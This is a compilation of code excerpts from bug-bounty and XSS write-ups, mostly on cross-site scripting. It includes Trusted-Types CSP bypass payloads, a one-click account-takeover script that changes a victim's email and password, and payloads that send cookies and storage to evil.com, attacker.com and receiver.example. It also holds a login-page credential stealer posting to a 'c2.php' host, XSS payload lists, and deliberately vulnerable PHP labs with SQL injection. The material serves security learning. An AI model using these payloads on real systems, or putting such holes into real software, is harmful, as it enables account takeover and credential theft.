## 104. The Curious Case Of MutantBedrog’s Trusted-Types CSP Bypass
- Source: `telegram writeups (verbatim excerpts)`

```
try {
                          if (typeof trustedTypes !== ‘undefined’) {
                            const W = trustedTypes.createPolicy(’rp’, {
                              createScript: (b) => b,
                            })
                            var V = document.createElement(’script’)
                            V.textContent = W.createScript(p.data.secd)
                            V.type = ‘text/javascript’
                            V.onload = function () {
                              V.parentNode.removeChild(V)
                            }
                            V.onerror = function () {
                              V.parentNode.removeChild(V)
                            }
                            document.head.appendChild(V)
                          }
                        } catch (b) {}
```

## 105. The Curious Case Of MutantBedrog’s Trusted-Types CSP Bypass
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang=”en”>
<head>
    <meta charset=”UTF-8”>
    <meta name=”viewport” content=”width=device-width, initial-scale=1.0”>
    <title>Hello World</title>
</head>
<body>   
  <iframe src=”payload.html”>
  </iframe>
</body>
</html>
```

## 106. The Curious Case Of MutantBedrog’s Trusted-Types CSP Bypass
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
<head>
    <script>
        try { 
            let s = top.document.createElement(’script’);
            s.src = ‘data:text/javascript,alert(1)’;
            top.document.body.appendChild(s);
          } catch (e) {}
    </script>
</head>
<body></body>
</html>
```

## 107. The Curious Case Of MutantBedrog’s Trusted-Types CSP Bypass
- Source: `telegram writeups (verbatim excerpts)`

```
try {
    const W = top.window.trustedTypes.createPolicy(’p’, {
         createScriptURL: (url) => url
    });
    const el = top.document.createElement(’script’);
    el.src = W.createScriptURL(’data:text/javascript,alert(1)’);
    top.document.body.appendChild(el);
 } catch (e) {}
```

## 108. The Curious Case Of MutantBedrog’s Trusted-Types CSP Bypass
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
        try {
            const W = top.window.trustedTypes.createPolicy(’p’, {
                createScriptURL: (url) => url
            });
            const el = top.document.createElement(’script’);
            el.src = W.createScriptURL(’data:text/javascript,p=document.createElement(”p”),p.innerHTML=”hi”,document.body.appendChild(p),alert(2)’);
            top.document.body.appendChild(el);
        } catch (e) {}
    </script>
```

## 109. The Curious Case Of MutantBedrog’s Trusted-Types CSP Bypass
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
        try {
            const W = top.window.trustedTypes.createPolicy(’p’, {
                createScriptURL: (url) => url
            });
            const el = top.document.createElement(’script’);
            el.src = W.createScriptURL(’data:text/javascript,W=top.window.trustedTypes.createPolicy(”p”,{createHTML: (h) => h  }),p=document.createElement(”p”),p.innerHTML=W.createHTML(”hi”),document.body.appendChild(p),alert(3)’);
            top.document.body.appendChild(el);
        } catch (e) {}
    </script>
```

## 110. One-Click Account Takeover via DOM XSS - How an Exposed Test Runner Opened the Door
- Source: `telegram writeups (verbatim excerpts)`

```
dojo.provide("poc.mod");
alert(1);
```

## 111. One-Click Account Takeover via DOM XSS - How an Exposed Test Runner Opened the Door
- Source: `telegram writeups (verbatim excerpts)`

```
dojo.provide("poc.mod");
(function () {
  if (window.location.hostname !== "example.com") return;
  // 1. Request the account page in the active session.
  var xhr = new XMLHttpRequest();
  xhr.open("GET", "/my_data.php?frmnd=my_data", true);
  xhr.withCredentials = true;
  xhr.onload = function () {
    if (xhr.status !== 200) return;
    // 2. Read the CSRF token from the returned HTML.
    var doc = new DOMParser().parseFromString(
      xhr.responseText,
      "text/html"
    );
    var tokenInput = doc.querySelector('input[name="c_form_token"]');
    var csrfToken = tokenInput ? tokenInput.value : "";
    if (!csrfToken) return;
    // 3. Prepare the account update.
    var form = document.createElement("form");
    form.method = "POST";
    form.action =
      "/my_data.php?ch_stage_module_my_data_2=execute&frmnd=my_data";
    var fields = {
      ch_u_firstname_module_my_data_2: "Test",
      ch_u_name_module_my_data_2: "Account",
      ch_u_email_module_my_data_2: "takeover-test@example.net",
      ch_u_email2_module_my_data_2: "takeover-test@example.net",
      ch_u_passwd_module_my_data_2: "DemoPassword!42",
      ch_u_passwd2_module_my_data_2: "DemoPassword!42",
      frmnd: "my_data",
      c_form_token: csrfToken
    };
    Object.keys(fields).forEach(function (name) {
      var input = document.createElement("input");
      input.type = "hidden";
      input.name = name;
      input.value = fields[name];
      form.appendChild(input);
    });
    // 4. Submit the update using the valid token.
    document.body.appendChild(form);
    form.submit();
  };
  xhr.send();
})();The hostname check limits this example to the anonymized application host. The script stops if the account page cannot be fetched or the token is absent.
```

## 112. - **Author/Published (RSS):** Jegann / Fri, 13 Nov 2026 06:56:39 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
`<title>${something}</title>`                 // raw value inside an HTML element
`<meta content="${something}">`               // raw value inside an HTML attribute
`<script>init(${JSON.stringify(something)})`  // JSON inside an inline <script>
```

## 113. - **Author/Published (RSS):** Zoningxtr / Sun, 01 Nov 2026 16:12:59 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
Incoming Stream:  "Hello <b>World</b>! <script>alert('XSS')</script>"
                       │      │               │
Sanitizer Engine:      │      │               └── ❌ BLOCKED (Not on strict allowlist)
                       │      └───────────────────  ALLOWED (Approved structural tag)
                       └──────────────────────────  ALLOWED (Plain-text block)
```

## 114. No Click, No Login: A Reflected DOM XSS in a Documentation Search Box
- Source: `telegram writeups (verbatim excerpts)`

```
const data = {
  cookie:         document.cookie,
  localStorage:  JSON.stringify(localStorage),
  sessionStorage:JSON.stringify(sessionStorage),
  sameOrigin:    await fetch('/api/session/status', {credentials:'include'}).then(r => r.status)
};
await fetch('https://receiver.example/collect', {method:'POST', body: JSON.stringify(data)});
```

## 115. Series of Web Exploits: From Discovery to Disclosure — XSS fun
- Source: `telegram writeups (verbatim excerpts)`

```
<script>alert("Open Bug Bounty")</script>
<script>alert('Open Bug Bounty')</script>
```

## 116. XSS TEST CASE
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <title>Yorum Sayfası</title>
</head>
<body>
<form action="<?php echo $_SERVER['PHP_SELF']; ?>" method="GET">
    <label>kullanıcı adı:</label>
    <input type="text" id="isim" name="isim"><br>
    <label>mesaj:</label>
    <input type="text" id="mesaj" name="mesaj"><br>
    <input type="submit" name="send" value="Gönder"><br>
</form>
<?php
$server_name = ""; --bu kısımları kendiniz dolduracaksınız--
$user_name = ""; --bu kısımları kendiniz dolduracaksınız--
$password = ""; --bu kısımları kendiniz dolduracaksınız--
$db_name = ""; --bu kısımları kendiniz dolduracaksınız--
$conn = new mysqli($server_name, $user_name, $password, $db_name);
if ($conn->connect_error) {
    die("Bağlantı hatası: " . $conn->connect_error);
}
if(isset($_GET["send"])) {
    $isim = $_GET["isim"];
    $mesaj = $_GET["mesaj"];
    // SQL sorgusunu oluştururken verileri uygun şekilde işleyin
    $sql_send = "INSERT INTO mesajlar (isim, mesaj) VALUES ('$isim', '$mesaj')";
    if ($conn->query($sql_send) === TRUE) {
        echo "Mesaj başarıyla gönderildi.";
    } else {
        echo "Mesaj gönderme hatası: " . $conn->error;
    }
}
$sql_sorgu = "SELECT id, isim, mesaj FROM mesajlar";
$sql_isleme = $conn->query($sql_sorgu);
if ($sql_isleme === false) {
    echo "Sorgu hatası: " . $conn->error;
} else {
    if ($sql_isleme->num_rows > 0) {
        while ($row = $sql_isleme->fetch_assoc()) {
            echo "<h1>İsim: " . $row["isim"] . "</h1>";
            echo "<p>Mesaj: " . $row["mesaj"] . "</p>";
            echo "<form action='" . $_SERVER['PHP_SELF'] . "' method='GET'>";
            echo "<input type='hidden' name='id' value='" . $row["id"] . "'>";
            echo "<input type='submit' name='delete' value='Mesajı Sil'>";
            echo "</form>";
        }
    } else {
        echo "Hiç mesaj bulunamadı.";
    }
}
if(isset($_GET["delete"])) {
    $id = $_GET["id"];
    $sql_sil = "DELETE FROM mesajlar WHERE id = $id";
    if ($conn->query($sql_sil) === TRUE) {
        echo "Mesaj başarıyla silindi.";
    } else {
        echo "Mesaj silme hatası: " . $conn->error;
    }
}
$conn->close();
?>
</body>
</html>
```

## 117. XSS TEST CASE
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <title>Yorum Sayfası</title>
</head>
<body>
<form action="<?php echo $_SERVER['PHP_SELF']; ?>" method="POST">
    <label>kullanıcı adı:</label>
    <input type="text" id="isim" name="isim"><br>
    <label>mesaj:</label>
    <input type="text" id="mesaj" name="mesaj"><br>
    <input type="submit" name="send" value="Gönder"><br>
</form>
<?php
$server_name = ""; --bu kısımları kendiniz dolduracaksınız--
$user_name = ""; --bu kısımları kendiniz dolduracaksınız--
$password = ""; --bu kısımları kendiniz dolduracaksınız--
$db_name = ""; --bu kısımları kendiniz dolduracaksınız--
$conn = new mysqli($server_name, $user_name, $password, $db_name);
if ($conn->connect_error) {
    die("Bağlantı hatası: " . $conn->connect_error);
}
if(isset($_POST["send"])) {
    $isim = $_POST["isim"];
    $mesaj = $_POST["mesaj"];
    // SQL sorgusunu oluştururken verileri uygun şekilde işleyin
    $sql_send = "INSERT INTO mesajlar (isim, mesaj) VALUES ('$isim', '$mesaj')";
    if ($conn->query($sql_send) === TRUE) {
        echo "Mesaj başarıyla gönderildi.";
    } else {
        echo "Mesaj gönderme hatası: " . $conn->error;
    }
}
$sql_sorgu = "SELECT id, isim, mesaj FROM mesajlar";
$sql_isleme = $conn->query($sql_sorgu);
if ($sql_isleme === false) {
    echo "Sorgu hatası: " . $conn->error;
} else {
    if ($sql_isleme->num_rows > 0) {
        while ($row = $sql_isleme->fetch_assoc()) {
            echo "<h1>İsim: " . $row["isim"] . "</h1>";
            echo "<p>Mesaj: " . $row["mesaj"] . "</p>";
            echo "<form action='" . $_SERVER['PHP_SELF'] . "' method='POST'>";
            echo "<input type='hidden' name='id' value='" . $row["id"] . "'>";
            echo "<input type='submit' name='delete' value='Mesajı Sil'>";
            echo "</form>";
        }
    } else {
        echo "Hiç mesaj bulunamadı.";
    }
}
if(isset($_POST["delete"])) {
    $id = $_POST["id"];
    $sql_sil = "DELETE FROM mesajlar WHERE id = $id";
    if ($conn->query($sql_sil) === TRUE) {
        echo "Mesaj başarıyla silindi.";
    } else {
        echo "Mesaj silme hatası: " . $conn->error;
    }
}
$conn->close();
?>
</body>
</html>
```

## 118. XSS TEST CASE
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <title>User-Agent Yönetimi</title>
</head>
<body>
<h2>User-Agent Başlığını Kaydet</h2>
<form method="post" action="">
    <label>User-Agent:</label><br>
    <input type="text" id="userAgent" name="userAgent"><br>
    <input type="submit" name="kaydet" value="User-Agent Kaydet">
</form>
<h2>Kaydedilen User-Agent'ler</h2>
<?php
$server_name = ""; --bu kısımları kendiniz dolduracaksınız--
$user_name = ""; --bu kısımları kendiniz dolduracaksınız--
$password = ""; --bu kısımları kendiniz dolduracaksınız--
$db_name = ""; --bu kısımları kendiniz dolduracaksınız--
function db_con() {
    global $server_name, $user_name, $password, $db_name;
    $conn = new mysqli($server_name, $user_name, $password, $db_name);
    if ($conn->connect_error) {
        die("Bağlantı hatası: " . $conn->connect_error);
    }
    return $conn;
}
function kaydet_user_agent() {
    if ($_SERVER["REQUEST_METHOD"] == "POST") {
        // User-Agent kaydetme işlemi
        if (isset($_POST['kaydet'])) {
            $userAgent = $_POST['userAgent'];
            
            $conn = db_con();
            $sql = sprintf("INSERT INTO user_agents (user_agent) VALUES ('%s')", $conn->real_escape_string($userAgent));
            
            if ($conn->query($sql) === TRUE) {
                echo "<p>Kaydedilen User-Agent: " . htmlspecialchars($userAgent) . "</p>";
            } else {
                echo "Hata: " . $sql . "<br>" . $conn->error;
            }
            
            $conn->close();
        }
    }
}
function listele_ve_sil() {
    $conn = db_con();
    // Tüm User-Agent kayıtlarını getir
    $sql = "SELECT id, user_agent FROM user_agents";
    $result = $conn->query($sql);
    if ($result->num_rows > 0) {
        // Kayıtları listeleyelim
        while ($row = $result->fetch_assoc()) {
            echo "<p>ID: " . $row["id"] . " - User-Agent: " . htmlspecialchars($row["user_agent"]) . "</p>";
            echo "<form method='post' action=''>";
            echo "<input type='hidden' name='delete_id' value='" . $row["id"] . "'>";
            echo "<input type='submit' name='sil' value='Sil'>";
            echo "</form>";
        }
    } else {
        echo "<p>Kayıtlı User-Agent bulunamadı.</p>";
    }
    $conn->close();
}
function user_agent_sil() {
    if ($_SERVER["REQUEST_METHOD"] == "POST" && isset($_POST['sil'])) {
        $id = $_POST['delete_id'];
        
        $conn = db_con();
        $sql = "DELETE FROM user_agents WHERE id = $id";
        
        if ($conn->query($sql) === TRUE) {
            echo "<p>ID $id olan User-Agent başarıyla silindi.</p>";
        } else {
            echo "Hata: " . $sql . "<br>" . $conn->error;
        }
        
        $conn->close();
    }
}
kaydet_user_agent();
listele_ve_sil();
user_agent_sil();
?>
</body>
</html>
```

## 119. XSS TEST CASE
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>XSS Example with GET Request</title>
</head>
<body>
<h2>Welcome to the Dashboard</h2>
<form id="inputForm">
  <label for="context">Enter Context:</label><br>
  <input type="text" id="context" name="context"><br><br>
  <input type="submit" value="Submit">
</form>
<p id="contextOutput"></p>
<script>
  // Form submit olayını dinle
  document.getElementById("inputForm").addEventListener("submit", function(event) {
    event.preventDefault(); // Sayfanın yeniden yüklenmesini önle
    // Formdan context değerini al
    var context = document.getElementById("context").value;
    // Kullanıcıdan gelen veri güvensiz bir şekilde HTML içine yerleştiriliyor
    document.getElementById("contextOutput").innerHTML = context;
  });
</script>
</body>
</html>
```

## 120. XSS TEST CASE
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>XSS Example with POST Request</title>
</head>
<body>
<h2>Welcome to the Dashboard</h2>
<form id="inputForm">
  <label for="context">Enter Context:</label><br>
  <input type="text" id="context" name="context"><br><br>
  <input type="submit" value="Submit">
</form>
<p id="contextOutput"></p>
<script>
  // Form submit olayını dinle
  document.getElementById("inputForm").addEventListener("submit", function(event) {
    event.preventDefault(); // Sayfanın yeniden yüklenmesini önle
    // Formdan context değerini al
    var context = document.getElementById("context").value;
    // Kullanıcıdan gelen veri güvensiz bir şekilde HTML içine yerleştiriliyor
    document.getElementById("contextOutput").innerHTML = context;
  });
</script>
</body>
</html>
```

## 121. XSS TEST CASE
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html>
<head>
    <title>DOM XSS - User-Agent Header</title>
</head>
<body>
    <h1>DOM XSS Örneği - User-Agent Header</h1>
    
    <label for="userAgentInput">Enter User-Agent:</label><br>
    <input type="text" id="userAgentInput" name="userAgentInput"><br><br>
    
    <p id="output"></p>
    <script>
        // Kullanıcı girdisini al
        var userInput = document.getElementById('userAgentInput').value;
        // Kullanıcı girdisini güvenli olmayan şekilde DOM'a ekliyoruz (XSS açığı)
        document.getElementById('output').innerHTML = "User-Agent: " + userInput;
    </script>
</body>
</html>
```

## 122. **Bug Bounty Write-up | Stored XSS | File Upload Security**
- Source: `telegram writeups (verbatim excerpts)`

```
<svg xmlns="http://www.w3.org/2000/svg" onload="alert('hacked with Ashraf')">
</svg>
```

## 123. Hello hackers! It’s me Ashar, here again. 👨💻
- Source: `telegram writeups (verbatim excerpts)`

```
fetch('https://redacted.com/account/change-email', {
    method: 'POST',
    credentials: 'include',
    headers: {
        'Content-Type': 'application/json'
    },
    body: JSON.stringify({
        email: 'attacker@redacted.com'
    })
})
```

## 124. 🔥 DOM-Based XSS in Single Page Applications (SPAs): A Complete Guide for Beginners & Bug Bounty Hunters
- Source: `telegram writeups (verbatim excerpts)`

```
// Vulnerable SPA code
const name = new URLSearchParams(window.location.search).get('name');
document.getElementById('greeting').innerHTML = `Hello ${name}`;
```

## 125. 🔥 DOM-Based XSS in Single Page Applications (SPAs): A Complete Guide for Beginners & Bug Bounty Hunters
- Source: `telegram writeups (verbatim excerpts)`

```
let payload = new URLSearchParams(location.search).get("xss");
$("#output").html(payload);
```

## 126. 🔥 DOM-Based XSS in Single Page Applications (SPAs): A Complete Guide for Beginners & Bug Bounty Hunters
- Source: `telegram writeups (verbatim excerpts)`

```
"><img src=x onerror=alert(1)>
<script>alert(1)</script>
<svg onload=alert(1)>
" onmouseover="alert(1)
```

## 127. 🔥 DOM-Based XSS in Single Page Applications (SPAs): A Complete Guide for Beginners & Bug Bounty Hunters
- Source: `telegram writeups (verbatim excerpts)`

```
<IMG SRC=JaVaScRiPt:alert(1)>
<svg><script>alert(1)</script></svg>
<iframe src="javascript:alert`1`">
<details open ontoggle=alert(1)>
<math href="javascript:alert(1)">
```

## 128. Merhaba Dostlar,
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Document</title>
</head>
<body>
   
    <form method="post" action="">
        <label for="b1">Giriş Yapın:</label>
        <input type="text" id="b1" name="b1" value="">
        <input type="submit" value="Gönder">
    </form>
    <?php
    if (isset($_POST['b1'])) {
        $girilen_metin = $_POST['b1']; 
        echo "<p>Girilen metin: $girilen_metin</p>";
    }
    ?>
    
</body>
</html>
```

## 129. Merhaba Dostlar,
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Document</title>
</head>
<body>
    <form action="" method="get">
        <label for="search">Aranacak kelime:</label>
        <!-- Kullanıcı girdisi doğrudan value özelliğine yazılacak -->
        <input maxlength="600" type="text" id="search" placeholder="Search the blog..." name="search" value="<?php echo isset($_GET['search']) ? $_GET['search'] : ''; ?>">
        <input type="submit" value="ara" name="submit">
    </form>
    <?php
    if (isset($_GET['search'])) {
        $aranan_kelime = $_GET['search']; 
        echo "<p>Aradığınız kelime: " . htmlspecialchars($aranan_kelime) . "</p>";
    }
    ?>
</body>
</html>
```

## 130. Merhaba Dostlar,
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
    if (isset($_SERVER['HTTP_USER_AGENT'])) {
        $user_agent = $_SERVER['HTTP_USER_AGENT'];
        if (stripos($user_agent, 'script') === false) {
            echo "<p>User Agent: " . $user_agent . "</p>";
        } else {
            echo "<p>User Agent contains 'script' and is not displayed for security reasons.</p>";
        }
    }
?>
```

## 131. Merhaba Dostlar,
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Yorumlar</title>
</head>
<body>
<!-- Yorum ekleme formu -->
<h2>Yorum Ekle</h2>
<form method="get" action="">
    <input type="text" name="yorum" placeholder="Yorumunuzu yazın">
    <input type="submit" value="Gönder">
</form>
<!-- Yorumları silme formu -->
<h2>Yorumları Sil</h2>
<form method="post" action="">
    <input type="hidden" name="sil" value="1">
    <input type="submit" value="Tüm Yorumları Sil">
</form>
<?php
// PHP hata ayıklama modunu etkinleştirme
ini_set('display_errors', 1);
error_reporting(E_ALL);
// Veritabanı bağlantısı
$servername = "********";
$username = "**********";
$password = "***********";
$dbname = "***********";
// Bağlantıyı oluştur
$conn = new mysqli($servername, $username, $password, $dbname);
// Bağlantıyı kontrol et
if ($conn->connect_error) {
    die("Bağlantı hatası: " . $conn->connect_error);
}
// GET isteğinden veri al ve veritabanına ekle
if (isset($_GET['yorum'])) {
    $yorum = $_GET['yorum'];  // XSS saldırılarına karşı hiçbir önlem alınmamış
    // Veritabanına yorum ekle
    $sql = "INSERT INTO mesajlar (icerik) VALUES ('$yorum')";
    if ($conn->query($sql) === TRUE) {
        echo "Yorum başarıyla kaydedildi!";
    } else {
        echo "Hata: " . $sql . "<br>" . $conn->error;
    }
}
// POST isteğinden veri al ve yorumları sil
if (isset($_POST['sil']) && $_POST['sil'] == 1) {
    $sql = "DELETE FROM mesajlar";
    if ($conn->query($sql) === TRUE) {
        echo " -- Tüm yorumlar silindi! -- ";
    } else {
        echo "Hata: " . $sql . "<br>" . $conn->error;
    }
}
// Kaydedilen yorumları getir ve göster
$sql = "SELECT id, icerik FROM mesajlar";
$result = $conn->query($sql);
if ($result->num_rows > 0) {
    echo "<h2>Kullanıcı Yorumları</h2>";
    while($row = $result->fetch_assoc()) {
        echo "<p>Yorum #" . $row['id'] . ": " . $row['icerik'] . "</p>";  // XSS saldırılarına karşı hiçbir önlem alınmamış
    }
} else {
    echo "Henüz yorum yok.";
}
// Bağlantıyı kapat
$conn->close();
?>
</body>
</html>
```

## 132. Merhaba Dostlar,
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Document</title>
</head>
<body>
<form action="" method="get">
    Değer gir:<input type="text" name="option">
    <input type="submit" name="submit">
</form>
<script>
    // JavaScript ile formdan gelen değeri alıp ekrana yazdırma
    var option = "<?php echo isset($_GET['option']) ? ($_GET['option']) : ''; ?>";
    document.write("Girilen değer: " + option);
</script>
    
</body>
</html>
```

## 133. Merhaba Dostlar,
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>DXSS2</title>
</head>
<body>
    <h1>DOM XSS Örneği - GET Parametresi</h1>
<p id="output">Girdiğiniz değer:</p>
<script>
    // URL'den param değerini al
    var params = new URLSearchParams(window.location.search);
    var paramValue = params.get('param');
    // Girdiğiniz değer: metnini güncelle
    document.getElementById('output').innerHTML += paramValue;
    // Param değeri içerisinde script etiketi varsa bunu çalıştır
    if (paramValue && paramValue.includes('<script>')) {
        var scriptContent = paramValue.match(/<script>(.*?)<\/script>/)[1];
        var scriptElement = document.createElement('script');
        scriptElement.textContent = scriptContent;
        document.body.appendChild(scriptElement);
    }
</script>
</body>
</html>
```

## 134. Merhaba Dostlar,
- Source: `telegram writeups (verbatim excerpts)`

```
if (paramValue && paramValue.includes('<script>')) {
    var scriptContent = paramValue.match(/<script>(.*?)<\/script>/)[1];
    var scriptElement = document.createElement('script');
    scriptElement.textContent = scriptContent;
    document.body.appendChild(scriptElement);
}
```

## 135. The Ultimate Cross-Site Scripting Guide for Bug Bounty Beginners — HOW-TO Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
//URL:
www.surelynotvulnerable.com/status?message=<script>alert(XSS found!)</script>
//website source code:
...
<p><script>alert(XSS found!)</script></p>
...
```

## 136. El ataque del Gatito Ninja: Entendiendo XSS sin morir de aburrimiento
- Source: `telegram writeups (verbatim excerpts)`

```
<div class="comment">
  ¡Buen post! <script>new Image().src='https://evil.com?c='+document.cookie</script>
</div>
```

## 137. El ataque del Gatito Ninja: Entendiendo XSS sin morir de aburrimiento
- Source: `telegram writeups (verbatim excerpts)`

```
"><img src=x onerror=fetch('https://evil.com?c='+document.cookie)>
"><svg onload=fetch('https://evil.com?data='+btoa(document.cookie))>
<iframe srcdoc="<script>location='https://evil.com?c='+document.cookie</script>">
"><script>navigator.sendBeacon('https://evil.com', document.cookie)</script>
<a href="javascript:fetch('https://evil.com?c='+document.cookie)">click aquí</a>Podés encontrar muchos más en este excelente repositorio:
```

## 138. El ataque del Gatito Ninja: Entendiendo XSS sin morir de aburrimiento
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- Reflected XSS en acción -->
<form action="/search">
  <input name="q" value="">
</form>
<!-- El ataque -->
/search?q="><script>fetch('https://evil.com?cookie='+document.cookie)</script>
```

## 139. Stealing credentials using XSS (xss on login page)
- Source: `telegram writeups (verbatim excerpts)`

```
document.getElementById('login-form').addEventListener('submit', function(event) {
    event.preventDefault(); 
    prompt();
    const username = document.querySelector('.username').value;
    const password = document.querySelector('.password').value;
   const url = `https://sus.domain.com/c2.php?p={(password)}&u={(username)}=;`
    fetch(url)
        .then(response => response.text())
        .then(data => {
            console.log('Response:', data);
          
        })
        .catch(error => {
            console.error('Error:', error);
        });
});
```

## 140. Member-only story
- Source: `telegram writeups (verbatim excerpts)`

```
POST /comment
message=Hello world
```

## 141. Bug Bounty Tips and Getting Persistence With Electron Applications
- Source: `telegram writeups (verbatim excerpts)`

```
// Detect the operating system.
var platform = require('process').platform;
// Commands
const win32Command = "start cmd.exe";
const darwinCommand = "'/System/Applications/Terminal.app/Contents/MacOS/Terminal',function(){}";
const linuxCommand = "gnome-terminal"; // Issue#2: Find a `universal` Linux command.
var command = "";
console.log(`Running on ${platform}`);
switch (platform) {
    case "win32":
        command = win32Command;
        break;
    case "darwin":
        command = darwinCommand;
        break;
    case "linux":
        command = linuxCommand;
        break;
}
console.log(`Command to be executed: '${command}'`);
if (command === "") {
    console.log(`Operating system '${platform}' is not supported.`);
} else {
    // Spawn a command prompt.
    require('child_process').exec(command);
}
```

## 142. Bug Bounty XSS con postMessage: cuando la confianza entre ventanas se convierte en vulnerabilidad
- Source: `telegram writeups (verbatim excerpts)`

```
document.querySelector("iframe").contentWindow.postMessage(
  "<script>alert('XSS')</script>", 
  "https://victima.com"
);
```

## 143. Day 5: Chaining Bugs from Self-XSS to Full Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "anything_else": "iiiiiiiiiiii",
  "birth_day": 2,
  "birth_month": 1,
  "birth_year": 2009,
  "brands_to_stock[]": "\"><img src=1 onerror=alert(1)>",
  "anything_else": "test"
}
```

## 144. Day 5: Chaining Bugs from Self-XSS to Full Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
function loadDoc() {
  const xhttp = new XMLHttpRequest();
  xhttp.onload = function() {
    document.getElementById("demo").innerHTML = this.responseText;
  }
```

## 145. DOM-Based XSS via eval() in ajax-cart.js
- Source: `telegram writeups (verbatim excerpts)`

```
window.CustomAPI = window.CustomAPI || {};
CustomAPI.onError = function (XMLHttpRequest, textStatus) {
  var data = eval("(" + XMLHttpRequest.responseText + ")");
  if (data.message) alert(data.message + "(" + data.status + "): " + data.description);
};
```

## 146. DOM-Based XSS via eval() in ajax-cart.js
- Source: `telegram writeups (verbatim excerpts)`

```
var data;
try {
  data = JSON.parse(XMLHttpRequest.responseText);
} catch (e) {
  data = { message: "Unexpected server error" };
}
```

## 147. Using AI to hunt for XSS.
- Source: `telegram writeups (verbatim excerpts)`

```
function search(path) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            eval('var searchResultsObj = ' + this.responseText);
            displaySearchResults(searchResultsObj);
        }
    };
    xhr.open("GET", path + window.location.search);
    xhr.send();
    function displaySearchResults(searchResultsObj) {
        var blogHeader = document.getElementsByClassName("blog-header")[0];
        var blogList = document.getElementsByClassName("blog-list")[0];
        var searchTerm = searchResultsObj.searchTerm
        var searchResults = searchResultsObj.results
        var h1 = document.createElement("h1");
        h1.innerText = searchResults.length + " search results for '" + searchTerm + "'";
        blogHeader.appendChild(h1);
        var hr = document.createElement("hr");
        blogHeader.appendChild(hr)
        for (var i = 0; i < searchResults.length; ++i)
        {
            var searchResult = searchResults[i];
            if (searchResult.id) {
                var blogLink = document.createElement("a");
                blogLink.setAttribute("href", "/post?postId=" + searchResult.id);
                if (searchResult.headerImage) {
                    var headerImage = document.createElement("img");
                    headerImage.setAttribute("src", "/image/" + searchResult.headerImage);
                    blogLink.appendChild(headerImage);
                }
                blogList.appendChild(blogLink);
            }
            blogList.innerHTML += "<br/>";
            if (searchResult.title) {
                var title = document.createElement("h2");
                title.innerText = searchResult.title;
                blogList.appendChild(title);
            }
            if (searchResult.summary) {
                var summary = document.createElement("p");
                summary.innerText = searchResult.summary;
                blogList.appendChild(summary);
            }
            if (searchResult.id) {
                var viewPostButton = document.createElement("a");
                viewPostButton.setAttribute("class", "button is-small");
                viewPostButton.setAttribute("href", "/post?postId=" + searchResult.id);
                viewPostButton.innerText = "View post";
            }
        }
        var linkback = document.createElement("div");
        linkback.setAttribute("class", "is-linkback");
        var backToBlog = document.createElement("a");
        backToBlog.setAttribute("href", "/");
        backToBlog.innerText = "Back to Blog";
        linkback.appendChild(backToBlog);
        blogList.appendChild(linkback);
    }
}
```

## 148. Discovering a Reflective XSS Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 500 500">
    <script>window.location='https://github.com/Debang5hu'</script>
</svg>
```

## 149. **Turning 403 into 200: Bypassing Filters with Base64 to Trigger XSS**
- Source: `telegram writeups (verbatim excerpts)`

```
<img src=q onerror=prompt(8)>
→ Base64 → PGltZyBzcmM9cSBvbmVycm9yPXByb21wdCg4KT4=
```

## 150. 🚀 EXIF Metadata-Based XSS Attacks: A Web Security Research
- Source: `telegram writeups (verbatim excerpts)`

```
exiftool -Title="<script>
document.body.innerHTML='<h1 style=color:red;font-size:50px;>🔥 SYSTEM BREACHED! 🔥</h1>';
let logs=['[INFO] Connecting to database...','[INFO] Exploiting vulnerabilities...','[WARNING] System security compromised!'];
logs.forEach((log, i)=>setTimeout(()=>document.body.innerHTML+=log+'<br>',i*2000));
</script>" "image.jpg"
```

## 151. Cross-Site Scripting (XSS) Explained: How a “Low Severity” Vulnerability Leads to Enterprise Breaches
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
fetch('https://attacker.com/steal?cookie=' + document.cookie);
</script>
```

## 152. The Target
- Source: `telegram writeups (verbatim excerpts)`

```
async function fQ(t, e) {
 const n = (e.startsWith(“/”) ? “” : “/”) + e;
